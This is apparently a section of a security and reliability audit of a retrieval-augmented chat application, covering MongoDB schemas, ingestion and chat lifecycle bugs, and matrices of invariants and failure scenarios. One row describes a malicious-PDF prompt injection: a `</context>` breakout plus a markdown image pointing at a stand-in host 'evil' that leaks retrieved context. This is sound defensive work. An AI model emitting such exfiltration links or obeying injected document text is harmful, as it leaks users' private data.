# 07 — Data Integrity, System Invariants, and Reliability (`DATA-01`, `DATA-02`, `REL-01`, `CON-01`, `BIZ-01`)

## 1. Database Engineering Review (`DATA-01`)
- **Collections Observed (`backend/database.py:17-19`):**
  1. `users`: `{_id, email, fullname, hashed_password, auth_provider?, created_at?}` — No unique index on `email`; `auth_provider` absent on password registrations; `created_at` absent on OAuth registrations.
  2. `chats`: `{_id, chat_id, user_email, title, created_at, messages[]}` — No unique index on `chat_id`; no index on `(user_email, created_at)`; unbounded `messages[]` array embedded in one BSON doc (16MB MongoDB ceiling).
  3. `documents` (chunks): `{_id, filename, page, chunk_index, text, embedding[768], user_email, embedding_provider, embedding_model, embedding_dimensions, section?}` — Acts solely as chunk storage; **no parent `documents` metadata entity**; no indexes declared in code (`DATA-002`); Atlas `vector_index` JSON schema missing from repo.
- **Connection & Timeout Configuration (`database.py:15`):** `AsyncIOMotorClient(MONGODB_URI)` leaves `serverSelectionTimeoutMS=30000` (30s), `connectTimeoutMS=20000` (20s), `socketTimeoutMS=None` (infinite!), and `maxPoolSize=100` defaults (`REL-001`).

---

## 2. Entity Lifecycle & Proposed State Machines (`DATA-02`)

### 2.1 Current vs. Required Document Lifecycle
- **Current:** Upload -> RAM parse -> Embed all chunks -> single `insert_many` -> Done (no metadata table, duplicate uploads insert duplicate chunks, encrypted PDFs 500, slash filenames undeletable).
- **Target State Machine:** `UPLOADING -> EXTRACTING -> EMBEDDING -> PERSISTING -> INDEX_VERIFYING -> READY` (with terminal `FAILED` / `DELETING` states, SHA-256 content hash, and atomic replacement via `doc_id` generation/cleanup).

### 2.2 Chat Turn Lifecycle (`DATA-001`)
- **Current Bug:** New `chat_id` inserts empty `chat_doc` + commits title *before* `generate_chat_response` -> LLM/embedding errors leave orphaned empty chats (`ADV-07`).
- **Concurrent Turn Race:** Two simultaneous `POST /chat` calls on the same `chat_id` both read stale `messages[]` and both `$push` turns, interleaving history and duplicating title LLM calls.

---

## 3. System Invariants Verification Matrix (`BIZ-01`)

| # | Invariant | Current Enforcement | Can Be Violated? | DB Constraint? | Existing Tests? | Safe Verification Result |
|---|---|---|---|---|---|---|
| I-1 | Only authorized users access protected resources | `get_current_user` + `CSRFMiddleware` | **Yes (`SEC-001`, `SEC-002`, `SEC-003`)** | No | Mocked | Violated dynamically (Vercel regex, CSRF Mode B, OAuth takeover, post-logout replay) |
| I-2 | Every chunk belongs to a valid document record | None (no `documents` table) | **Yes (`ING-001`)** | No | No | Confirmed: duplicate uploads stack orphaned/duplicate chunks |
| I-3 | Every searchable embedding belongs to an authorized chunk | `$vectorSearch` `user_email` filter | **Partial (`SEC-007`)** | No | Mocked | Multi-KB isolation absent (`SEC-007`); Atlas index filter unverified live |
| I-4 | Deleted documents cannot be retrieved | `delete_many({user_email, filename})` | **Yes (`ING-001`)** | No | No | Confirmed: `sub/dir.pdf` uploads 200 OK then returns 404 on DELETE |
| I-5 | Failed ingestion cannot masquerade as success | Embed failure aborts pre-`insert_many` | **Partial (`ING-001`)** | No | Mocked (`test_22`/`23`) | Confirmed pre-insert abort, but encrypted PDF returns 500 & no staging/retry |
| I-6 | Duplicate retries do not create duplicate records | None | **Yes (`ING-001`, `DATA-001`, `DATA-002`)** | **No unique indexes** | No | Confirmed: duplicate upload inserts 2x chunks; `/api/register` race possible |
| I-7 | Every valid citation resolves to legitimate evidence | Heuristic post-filter | **Yes (`CITE-001`, `CITE-002`)** | No | Flawed (`test_4`) | Confirmed: `i==0` forced citation on abstention + substring overlap bug |
| I-8 | Incompatible embedding spaces cannot mix silently | Metadata stored on chunks only | **Yes (`EMB-001`)** | No | No | Confirmed: `$vectorSearch` never filters by `embedding_model`/`dimensions` |
| I-9 | Provider failures cannot corrupt conversation state | None on Turn 1 | **Yes (`DATA-001`)** | No | No | Confirmed: orphaned empty chat inserted before generation failure |
| I-10 | Selected model matches invoked model | `get_provider_client(p, m)` | **Partial (`LLM-001`)** | N/A | Yes (`test_6`) | Chat matches selection; title/condense hardcode `groq` regardless |
| I-11 | Unanswerable questions do not emit fabricated certainty | System prompt only | **Yes (`CITE-001`, `RET-001`)** | N/A | No | Confirmed: low-score chunks injected + citation forced |
| I-12 | Failed operations cannot return misleading success states | Try/except in `/upload`, `/chat` | **Partial (`SEC-006`, `LLM-001`)** | N/A | Partial | Unhandled 500s lack CORS; disabled Groq silently returns `"New Conversation"` |

---

## 4. Cross-Domain Failure Matrix

| Scenario | Actual Behavior Observed / Traced | Affected Invariants | Verification |
|---|---|---|---|
| **Ingestion retry + DB failure** | First upload creates chunks (`200`), or client retries after slow timeout -> duplicate chunks (`2x`); DB error aborts single `insert_many` | I-2, I-6 | `ADV-05`, `services.py:181` |
| **Document deletion + stale vector index** | `delete_many` deletes chunks; eventual Atlas vector index lag isn't checked, and slash filenames (`sub/dir.pdf`) return `404` and stay indexed forever | I-4 | `ADV-05` (`404` confirmed) |
| **Embedding model change + queries** | Existing chunks retain old `embedding_model` vectors while new queries embed with new model; `$vectorSearch` mixes or fails silently | I-8 | `services.py:308-353` |
| **Provider timeout + frontend retry** | `AsyncOpenAI` hangs up to `600s` (`max_retries=2`); user refreshes or retries -> duplicate Turn 1 orphan chats & duplicate upstream billing | I-6, I-9 | `ADV-07`, `run_adversarial_2.py` |
| **Conversation switch during active answer** | Frontend `ChatBox` (`inFlightRef.valid = false`) cleanly drops UI append while backend still finishes and persists reply to original `chat_id` (good!) | N/A (Mitigated) | `ChatBox.jsx:116-193`, `ChatBox.test.jsx` |
| **Malicious PDF + Markdown rendering** | `</context>` breakout (`SEC-009`) + `![track](https://evil/leak)` in Caddy (no CSP `img-src`) leaks context via browser fetch (`SEC-008`) | I-1 | Static (`services.py:380`, `Caddyfile`) |
| **OAuth/JWT expiration + active session** | On `401`, `main.jsx:144` clears `localStorage` token without resetting `App.jsx` `user` state -> stranded authenticated UI | UI-server auth sync | Static (`main.jsx:143-145`) |
| **Concurrent deletion + citation lookup** | Citations are baked into stored assistant text string; deleting a file leaves dead citation chips in past chats (acceptable if clearly marked unavailable) | I-7 | Static (`services.py:458`) |
| **Deployment restart during ingestion** | In-flight RAM `pdf_bytes` and computed embeddings are lost (`CON-001`); no DB `PROCESSING` state to report interrupted status | I-2, I-5 | Static (`services.py:100-184`) |
| **Database outage + retries** | `Motor` hangs 30s (`serverSelectionTimeoutMS`) and routes without `try/except` crash through `ServerErrorMiddleware` losing CORS headers | Availability, API contract | `task-133` traceback + `ADV-06` |
| **Large PDF upload + concurrent `/chat`** | Sync `pypdf` (`3.38s/200p`) + sync `bcrypt` (`623ms`) block the single Uvicorn event loop, stalling `/chat` and `/health` | Concurrency responsiveness | `perf_bench.py`, `run_adversarial_3.py` |
| **Model context limit + source truncation** | Assistant turns chopped at 400 chars; up to 12 chunks stuffed unbudgeted (`CTX-001`), risking silent overflow errors on smaller models | Groundedness | `services.py:358-420` |
